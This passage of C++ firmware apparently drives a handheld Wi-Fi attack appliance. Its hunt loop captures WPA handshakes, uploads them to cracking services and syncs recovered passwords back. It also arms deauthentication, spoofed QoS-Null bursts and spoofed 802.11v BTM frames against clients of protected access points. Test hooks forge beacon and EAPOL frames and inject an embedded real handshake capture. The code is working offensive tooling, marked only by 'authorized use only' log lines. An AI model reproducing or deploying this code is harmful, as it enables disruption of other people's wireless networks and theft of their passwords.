    // PMF-protected APs) with spoofed QoS-Null bursts. WIDS-visible. The on-air verify greps the ARMED line.
    Serial.println(g_qosNullArmed
        ? "[QOSNULL] ARMED - stimulating observed clients of captured APs (authorized use only)"
        : "[QOSNULL] disarmed - no QoS-Null stimulation (arm via the provisioning portal)");
    // Announce the BTM-steering arm (ADR-0134): an armed appliance injects a spoofed 802.11v BTM Request at
    // PMF-Required APs it captures. Experimental (PMF survival unproven). The on-air verify greps the ARMED line.
    Serial.println(g_btmArmed
        ? "[BTM] ARMED - steering clients of PMF-required captured APs (experimental; authorized use only)"
        : "[BTM] disarmed - no BTM steering (arm via the provisioning portal)");
    g_supervisor->begin(millis());  // also seeds the hourly sync cadence (SyncSession::begin).
    g_ledDriver.begin();            // configure the LED GPIO now the Arduino core is up.
    g_ledSurface.begin(millis());   // light the LED in its hunting heartbeat.
    if (g_screen != nullptr) g_screen->begin(millis());  // draw the initial HUD on the panel.
    if (g_screenSleep != nullptr) g_screenSleep->begin(millis());  // light the panel full, seed the idle timer.
    g_running = true;
    Serial.println("[HUNT] discovering channels=1-13 (shipped hunt+upload+sync loop)");
    return true;
}

void huntLoopPump() {
    if (!g_running) return;
    const uint32_t now = millis();
    // Feed the real wall-clock to the rotated-PSK re-verification cadence (ADR-0072, §4 #33). std::time is
    // ~0 until the first STA window runs syncClock() (NTP), below kMinRealEpoch, so the cadence is inert
    // until then — the manifests guard on it. Set before the engine/supervisor tick so this iteration's
    // target selection and drain see the current clock. The gates read it on the app task only; onFrame is
    // untouched (§4 #8/#10).
    const uint32_t nowEpoch = static_cast<uint32_t>(std::time(nullptr));
    g_manifest->setVerificationClock(nowEpoch);
    g_submitted.setVerificationClock(nowEpoch);
    // The pwncrack submitted set shares the same rotated-PSK re-verification cadence (ADR-0072 / §4 #33),
    // fed only when the backend is wired (an unwired set is never queried, so its clock would be dead).
    if (g_pwncrackWired) g_pwncrackSubmitted.setVerificationClock(nowEpoch);
    g_engine->tick(now);
    g_supervisor->tick(now);   // publishes DrainStarted/DrainCompleted (and runs a due sync) onto the bus.
    // Fail loud on a submitted-store flush failure (§3, ADR-0065 #3): rare and not a cycle failure (the
    // uploads already landed, nothing to retry), but never silent, since a just-submitted BSSID may
    // re-upload next cycle. The supervisor itself does no serial I/O (it stays host-testable), so its
    // DrainOutcome becomes loud here, edge-gated on a new drain so a steady failure is logged once.
    const uint32_t drainCount = g_supervisor->drainCount();
    if (drainCount != g_lastLoggedDrainCount) {
        g_lastLoggedDrainCount = drainCount;
        if (g_supervisor->lastDrain().submittedStoreErrors > 0) {
            Serial.println("[ERROR] submitted-store flush failed; a landed upload may re-upload next cycle");
        }
    }
    g_ledSurface.tick(now);    // after the supervisor, so a status published this iteration shows now.
    if (g_screen != nullptr) g_screen->tick(now);  // likewise: render any status change this iteration.
    // Battery diagnostic (ADR-0091): emit `[BATT] mv=.. level=..` on each bucket change, the
    // machine-checkable half of verify:battery (the icon itself is the photographic half). The surface
    // did the one ADC read on its sample throttle; this only reads back the stashed result.
    // Inactivity backlight dimmer (ADR-0093): drive the backlight from idle time; log `[DIM] stage=...` on
    // each transition (the machine-checkable verify half). Backlight only — the loop above already ran the
    // full hunt tick, so capture/upload/sync continue through the dimmed and off stages (§4).
    if (g_screenSleep != nullptr) {
        const ScreenSleepStage stage = g_screenSleep->tick(now);
        if (stage != g_lastLoggedDimStage) {
            g_lastLoggedDimStage = stage;
            Serial.printf("[DIM] stage=%s\n", screenSleepStageName(stage));
        }
    }
    if (g_screen != nullptr && g_screen->batteryGaugePresent()) {
        const BatteryLevel level = g_screen->batteryLevel();
        const ChargeState charge = g_screen->batteryCharge();
        // Emit on a bucket OR charging-state change, and on a slow heartbeat: an edge-only line is invisible
        // to anything that attaches after boot (the verify, or an operator opening the serial monitor) while
        // the charge is steady, so the heartbeat guarantees the current state is seen within a bounded window.
        if (level != g_lastLoggedBatteryLevel || charge != g_lastLoggedCharge || reached(now, g_battLogDueMs)) {
            g_lastLoggedBatteryLevel = level;
            g_lastLoggedCharge = charge;
            g_battLogDueMs = now + kBattLogHeartbeatMs;
            Serial.printf("[BATT] mv=%lu level=%s charging=%s\n",
                          static_cast<unsigned long>(g_screen->batteryCellMilliVolts()),
                          batteryLevelName(level), chargeStateName(charge));
        }
    }
    // Deauth heartbeat (ADR-0029): only when armed, so a disarmed shipped binary stays silent on it.
    if (g_deauthArmed && reached(now, g_deauthHbDueMs)) {
        g_deauthHbDueMs = now + kDeauthHeartbeatMs;
        Serial.printf("[DEAUTH] txOk=%lu txFail=%lu capturing=%d\n",
                      static_cast<unsigned long>(g_engine->deauthTxOk()),
                      static_cast<unsigned long>(g_engine->deauthTxFail()),
                      g_engine->capturingBssid() != nullptr ? 1 : 0);
    }
    // Solicit heartbeat (ADR-0110 #5d): only when armed, so a disarmed shipped binary stays silent on it.
    // The repeating txOk line is what the on-air verify gates on (a boot-once line can be missed on the S3
    // USB-CDC, the slice-0028 lesson the deauth heartbeat above already encodes).
    if (g_solicitArmed && reached(now, g_solicitHbDueMs)) {
        g_solicitHbDueMs = now + kDeauthHeartbeatMs;
        Serial.printf("[SOLICIT] txOk=%lu txFail=%lu capturing=%d\n",
                      static_cast<unsigned long>(g_engine->solicitTxOk()),
                      static_cast<unsigned long>(g_engine->solicitTxFail()),
                      g_engine->capturingBssid() != nullptr ? 1 : 0);
    }
    // QoS-Null heartbeat (ADR-0132): only when armed, so a disarmed shipped binary stays silent on it. The
    // repeating txOk line is what the on-air verify gates on (the solicit/deauth boot-once lesson).
    if (g_qosNullArmed && reached(now, g_qosNullHbDueMs)) {
        g_qosNullHbDueMs = now + kDeauthHeartbeatMs;
        Serial.printf("[QOSNULL] txOk=%lu txFail=%lu capturing=%d\n",
                      static_cast<unsigned long>(g_engine->qosNullTxOk()),
                      static_cast<unsigned long>(g_engine->qosNullTxFail()),
                      g_engine->capturingBssid() != nullptr ? 1 : 0);
    }
    // BTM heartbeat (ADR-0134): only when armed, so a disarmed shipped binary stays silent on it. The
    // repeating txOk line is what the on-air verify gates on (the solicit/deauth/QoS-Null boot-once lesson).
    // txOk ticks once per PMF-Required target lock (one BTM per lock), so it climbs slower than the burst arms.
    if (g_btmArmed && reached(now, g_btmHbDueMs)) {
        g_btmHbDueMs = now + kDeauthHeartbeatMs;
        Serial.printf("[BTM] txOk=%lu txFail=%lu capturing=%d\n",
                      static_cast<unsigned long>(g_engine->btmTxOk()),
                      static_cast<unsigned long>(g_engine->btmTxFail()),
                      g_engine->capturingBssid() != nullptr ? 1 : 0);
    }
}

void huntLoopNoteInput(uint32_t nowMs) {
    // A board input (any key / the entry button pressed) wakes the dimmed screen (ADR-0093 decision 3).
    // A no-op when dimming is not wired (no display, or dimAfter=0, or a screenless/input-less board).
    if (g_screenSleep != nullptr) g_screenSleep->noteInput(nowMs);
}

const DrainOutcome& huntLoopLastDrain() {
    static DrainOutcome none;
    return g_supervisor != nullptr ? g_supervisor->lastDrain() : none;
}

uint32_t huntLoopDrainCount() { return g_supervisor != nullptr ? g_supervisor->drainCount() : 0; }

HuntSnapshot huntLoopSnapshot() {
    return g_engine != nullptr ? g_engine->huntSnapshot() : HuntSnapshot{};
}

const SyncOutcome& huntLoopLastSync() { return g_syncLogger.last(); }

uint32_t huntLoopSyncCount() { return g_syncLogger.count(); }

uint32_t huntLoopWebhookSentCount() { return g_webhook != nullptr ? g_webhook->sentCount() : 0; }

#ifdef SAPPER_TEST_HOOKS
void huntLoopInjectCrackedAlert() {
    if (!g_running) return;
    // A synthetic recovered password, published on the same bus the real sync uses (§4 invariant #2).
    // The value is not persisted to the manifest — this stimulus proves the surface path (bus → LED
    // flash), not the store round-trip (Scenario J already proves that).
    CrackedResult r;
    const uint8_t bssid[6] = {0x02, 0x53, 0x41, 0x50, 0x50, 0x52};
    std::memcpy(r.bssid, bssid, 6);
    std::strncpy(r.essid, "SAPPER-VERIFY", kCrackedEssidCap - 1);
    std::strncpy(r.password, "led-verify-stimulus", kCrackedPasswordCap - 1);
    Serial.println("[LED] injecting synthetic new-password fact (verify stimulus)");
    g_bus.publish(AppEvent::newPassword(r));
}
#endif

#ifdef SAPPER_TEST_HOOKS
void huntLoopInjectCaptureAlert() {
    if (!g_running) return;
    // A synthetic capture fact, published on the same bus the supervisor uses (§4 invariant #2). Identity
    // only — CaptureFact has no frame member (§4 #17) — so it proves the capture→webhook push path
    // (ADR-0035), not the pcap store. The webhook enqueues it only if capture-push is enabled in the
    // policy (the probe sets creds.notifyCaptured before huntLoopBegin) and the BSSID is new this run.
    // The last BSSID byte increments per call so a re-driving verify (which re-injects to give a
    // late-attaching monitor a fresh POST to witness) presents a DISTINCT network each time — the
    // one-push-per-BSSID dedup would otherwise suppress every re-injection after the first.
    static uint8_t seq = 0;
    CaptureFact c;
    const uint8_t bssid[6] = {0x02, 0x53, 0x41, 0x50, 0x50, seq++};
    std::memcpy(c.bssid, bssid, 6);
    std::strncpy(c.ssid, "SAPPER-VERIFY", sizeof(c.ssid) - 1);
    Serial.println("[WEBHOOK] injecting synthetic capture fact (verify stimulus)");
    g_bus.publish(AppEvent::handshakeCaptured(c));
}
#endif

#ifdef SAPPER_TEST_HOOKS
void huntLoopForceSyncDue() {
    if (!g_running) return;
    // begin() sets the scheduler's deadline to now, so isDue() is immediately true — the next STA window
    // runs the sync without waiting a real hour. This re-arms it even after a prior successful sync pushed
    // the deadline an hour out. Test-hooks only, so no shipped binary can force a sync (§4 invariant #4).
    g_scheduler.begin(millis());
    Serial.println("[SYNC] forced due (verify clock-advance stimulus)");
}
#endif

#ifdef SAPPER_TEST_HOOKS
void huntLoopDeferSync() {
    if (!g_running) return;
    // The scheduler's first sync is due at begin(), and a *failed* sync stays due (only success pushes it
    // out), so on a network-less bench it opens an STA window every retry — each one stops the engine, so
    // it never sustains Capturing. Push the deadline a full interval out (as a success would) so the
    // hunt-HUD verify can hunt uninterrupted. Test-hooks only (§4 invariant #4).
    g_scheduler.noteSynced(millis());
    Serial.println("[SYNC] deferred (hunt-HUD verify: no STA windows while proving the live HUD)");
}
#endif

#ifdef SAPPER_TEST_HOOKS
namespace {

// Inject the operator's embedded real handshake (gen/wpasec_test_pcap.h). The pcap may be link type
// 105 (raw 802.11) or 127 (radiotap) — the Adversary's captures are radiotap, so strip the per-frame
// radiotap header before feeding raw 802.11 to the collector, which keeps beacon + M1..M4 for the
// target BSSID. Re-serialized and uploaded, a real handshake is what exercises accepted/duplicate.
void injectRealPcap() {
    const uint8_t* pcap = kWpaSecTestPcap;
    const size_t len = kWpaSecTestPcapLen;
    if (len < 24) {
        Serial.println("[ERROR] embedded test pcap too small");
        return;
    }
    const bool radiotap = readLe32(pcap + 20) == 127;  // network field: 127 = radiotap-prefixed.

    // Resolve one record's 802.11 body (radiotap stripped). Returns false on a truncated/short record.
    auto frameOf = [&](size_t recOff, const uint8_t*& frame, uint16_t& frameLen) -> bool {
        if (recOff + 16 > len) return false;
        const uint32_t inclLen = readLe32(pcap + recOff + 8);
        const uint8_t* pkt = pcap + recOff + 16;
        if (recOff + 16 + inclLen > len) return false;
        if (radiotap) {
            if (inclLen < 4) return false;
            const uint16_t itLen = readLe16(pkt + 2);  // radiotap it_len.
            if (itLen >= inclLen) return false;
            frame = pkt + itLen;
            frameLen = static_cast<uint16_t>(inclLen - itLen);
        } else {
            frame = pkt;
            frameLen = static_cast<uint16_t>(inclLen);
        }
        return true;
    };

    const uint8_t* first = nullptr;
    uint16_t firstLen = 0;
    if (!frameOf(24, first, firstLen) || firstLen < 24) {
        Serial.println("[ERROR] embedded test pcap has no usable first frame");
        return;
    }
    uint8_t bssid[6];
    std::memcpy(bssid, first + 16, 6);  // Addr3 = BSSID; the collector keeps only this AP's frames.
    HandshakeCollector collector(bssid, 0);

    for (size_t off = 24; off + 16 <= len;) {
        const uint32_t inclLen = readLe32(pcap + off + 8);
        // Guard the advance against a corrupt/oversized length: without this, off + 16 + inclLen can wrap
        // size_t, regress `off`, and spin the loop forever on a malformed embedded pcap (verify tooling).
        if (inclLen > len - off - 16) break;
        const uint8_t* frame = nullptr;
        uint16_t frameLen = 0;
        if (frameOf(off, frame, frameLen) && frameLen >= 24) collector.ingest(frame, frameLen);
        off += 16 + inclLen;
    }

    if (!collector.isWpaSecValid()) {
        Serial.println("[ERROR] embedded test pcap did not yield a wpa-sec-valid handshake");
        return;
    }
    const CapturedHandshake& hs = collector.handshake();
    Serial.printf("[UPLOAD] real handshake reconstructed: ssid='%s' beacon=%d M1=%d M2=%d M3=%d M4=%d\n",
                  hs.ssid, hs.hasBeacon(), hs.has(HandshakeMessage::M1), hs.has(HandshakeMessage::M2),
                  hs.has(HandshakeMessage::M3), hs.has(HandshakeMessage::M4));
    Serial.println("[UPLOAD] injecting REAL handshake (embedded pcap) through the capture-ready seam");
    g_relay.onCaptureReady(hs);
}

}  // namespace

// Build the synthetic SAPPER beacon (BSSID kStimulusBssid, SSID "SAPPER", channel 1) into @p beacon,
// returning its length in @p len. Shared by the upload stimulus (fed to a local collector) and the
// hunt-HUD stimulus (fed through the engine's onFrame), so the two never drift.
void buildStimulusBeacon(uint8_t* beacon, uint16_t& len) {
    std::memset(beacon, 0, 64);
    beacon[0] = 0x80;                       // beacon.
    std::memset(&beacon[4], 0xFF, 6);       // broadcast.
    std::memcpy(&beacon[10], kStimulusBssid, 6);
    std::memcpy(&beacon[16], kStimulusBssid, 6);
    uint16_t bp = 24 + 12;                  // fixed body (timestamp/interval/capability).
    beacon[bp++] = 0x00;                    // SSID element,
    beacon[bp++] = 0x06;                    // length 6,
    std::memcpy(&beacon[bp], "SAPPER", 6);
    bp += 6;
    beacon[bp++] = 0x03;                    // DS Parameter Set,
    beacon[bp++] = 0x01;
    beacon[bp++] = 0x01;                    // channel 1.
    len = bp;
}

void huntLoopInjectHudStimulus() {
    if (!g_running || g_engine == nullptr) return;
    // Drive the engine into a *populated, persistent* Capturing state through the SAME seam a real sniffed
    // frame uses (§4 invariant #2): the engine's onFrame. The beacon makes the engine discover and target
    // kStimulusBssid; M1 then lands in its collector while it captures that BSSID, lighting the live HUD's
    // Beacon + M1 indicators (progress 2/5). Deliberately a PARTIAL handshake — beacon + M1, NO M2: a
    // wpa-sec-valid set (beacon+M1+M2) would make the engine report-and-advance immediately, so the
    // populated state would flash by, never sitting still for the panel `dump`. Beacon+M1 is not valid, so
    // the engine stays on the target for its whole capture window with a stable, dumpable HUD. This is how
    // the on-air hunt-HUD verify proves the HUD deterministically (ADR-0033 #5). Test-hooks-only — no
    // shipped binary compiles it, no serial command reaches it (§4 #4). Run the verify on a quiet channel
    // so the synthetic AP is the one the engine captures.
    uint8_t beacon[64];
    uint16_t bl = 0;
    buildStimulusBeacon(beacon, bl);
    g_engine->onFrame(beacon, bl, kStimulusRssi);

    uint8_t frame[160];
    uint16_t len = 0;
    appendEapol(frame, len, kStimulusBssid, kStimulusClient, 0x0088, /*fromAp=*/true);   // M1 (Ack) only.
    g_engine->onFrame(frame, len, kStimulusRssi);
}

void huntLoopInjectStimulus() {
    if (!g_running) return;
    if (kWpaSecTestPcapLen > 0) {  // an operator pcap is embedded — use it instead of the synthetic.
        injectRealPcap();
        return;
    }
    HandshakeCollector collector(kStimulusBssid, /*channel=*/1);  // matches the stimulus beacon.

    uint8_t beacon[64];
    uint16_t bl = 0;
    buildStimulusBeacon(beacon, bl);
    collector.ingest(beacon, bl);

    uint8_t frame[160];
    uint16_t len = 0;
    appendEapol(frame, len, kStimulusBssid, kStimulusClient, 0x0088, /*fromAp=*/true);   // M1 (Ack).
    collector.ingest(frame, len);
    appendEapol(frame, len, kStimulusBssid, kStimulusClient, 0x0108, /*fromAp=*/false);  // M2 (MIC).
    collector.ingest(frame, len);

    if (!collector.isWpaSecValid()) {
        Serial.println("[ERROR] stimulus handshake is not wpa-sec-valid — verify build is broken");
        return;
    }
    Serial.println("[UPLOAD] injecting stimulus handshake through the capture-ready seam");
    g_relay.onCaptureReady(collector.handshake());  // the same seam the engine calls (§4 invariant #2).
}
#endif  // SAPPER_TEST_HOOKS

}  // namespace sapper

#endif  // UNIT_TEST
